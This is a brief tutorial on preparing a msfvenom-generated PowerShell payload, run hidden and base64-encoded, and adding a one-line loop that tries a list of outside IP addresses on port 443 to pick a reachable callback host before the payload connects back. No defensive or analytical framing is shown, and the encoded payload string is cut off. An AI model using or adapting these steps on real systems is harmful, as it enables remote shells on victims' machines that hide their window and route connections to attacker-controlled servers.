Step 1. Create Payload with MSFVENOM.
 
**Step2. Edit the Payload.**
Copy the payload output from msfvenom starting at the word “powershell”. And Paste it into a text editor.

    `powershell.exe -nop -w hidden "powershell.exe -nop -w hidden -e aQBmACgAWwBJAG4AdABQAHQAcgBdA`

**Add this loop before the line: (This is a single line) Edit the $list and $port variables as needed.**
<code>
`$list = ('40.117.193.17', '40.117.193.12');$port = 443;foreach($ip in $list){;$TCPClient = New-Object System.Net.Sockets.TCPClient;$Task = $TCPClient.ConnectAsync($IP,$port);$wait = $Task.AsyncWaitHandle.WaitOne(2000,$False);if ($wait -eq $False){echo "Cannot Connect to $ip";$TCPClient.close()}else {echo "Connection Established to $ip";$TCPClient.close();break}};`
</code>